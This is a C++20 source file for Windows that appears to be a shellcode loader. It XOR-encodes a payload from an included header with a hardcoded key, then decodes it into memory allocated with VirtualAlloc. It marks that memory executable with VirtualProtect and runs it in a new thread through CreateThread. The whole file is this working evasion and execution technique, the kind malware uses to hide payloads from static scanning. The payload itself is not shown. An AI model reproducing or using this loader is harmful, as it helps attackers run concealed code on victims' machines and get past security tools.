#include <windows.h>   // Winapi -------
#include "payload.hpp" // Raw payload --
#include "macros.hpp"  // idk ----------

// -- C++20 module imports -------------------------------------------------------------------------
import lbyte.stx;
import std      ;

// -- Namespace aliases ----------------------------------------------------------------------------
using namespace std;
using namespace lbyte::stx;
using namespace lbyte::stx::seq;

namespace vw = ranges::views;

// -- Symmetric XOR transformation -----------------------------------------------------------------
fold func crypt(auto arr, auto key) {
    for ( var &&[byte, mask] : vw::zip(arr, cycle(key)) )
        byte ^= mask;

    return arr;
}

// -- Compile-time key and payload transformation --------------------------------------------------
expr key       = ct::vstr<"patatas">;
expr shellcode = crypt(payload::payload(), key);

func main() -> i32
{
    // -- Allocate writable memory for the payload -------------------------------------------------
    var exec_mem = own::adopt<fn::bind<&VirtualFree, fn::self, 0, MEM_RELEASE>()>(
        VirtualAlloc(
            null,
            shellcode.size(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE
        )
    );

    unless ( exec_mem ) {
        println(stderr, "[-] VirtualAlloc failed: {}", GetLastError());
        return EXIT_FAILURE;
    }

    // -- Copy the encoded payload into executable memory ------------------------------------------
    mem::write(exec_mem.get(), shellcode);
    crypt(
        span{
            rcast<u8*>(exec_mem.get()),
            shellcode.size()
        },
        key
    );

    println("[+] Payload copied successfully on: {}", ptr{exec_mem.get()});

    // -- Enable executable permissions ------------------------------------------------------------
    var old_protect = ulong{};
    var success     = VirtualProtect(
        exec_mem.get(),
        shellcode.size(),
        PAGE_EXECUTE_READ,
        &old_protect
    );

    unless ( success ) {
        println(stderr, "[-] VirtualProtect failed: {}", GetLastError());
        return EXIT_FAILURE;
    }

    println("[+] Creating thread...");

    // -- Launch the payload in a dedicated thread -------------------------------------------------
    var thread_id = u32{};
    var h_thread  = own::adopt_with(
        CreateThread(
            null,
            0x00,
            rcast<LPTHREAD_START_ROUTINE>( exec_mem.get()),
            null,
            0x00,
            rcast<LPDWORD>( &thread_id )
        ),
        []( void* handle ) noexcept {
            if ( handle and handle != INVALID_HANDLE_VALUE )
                CloseHandle( handle );
        }
    );

    unless ( h_thread ) {
        println(stderr, "[-] CreateThread failed: {}", GetLastError());
        return EXIT_FAILURE;
    }

    // -- Wait for execution to complete -----------------------------------------------------------
    println("[+] Thread {} initialized. Waiting for execution...", thread_id);
    WaitForSingleObject( h_thread.get(), INFINITE );

    println("[+] Execution finished.");
}
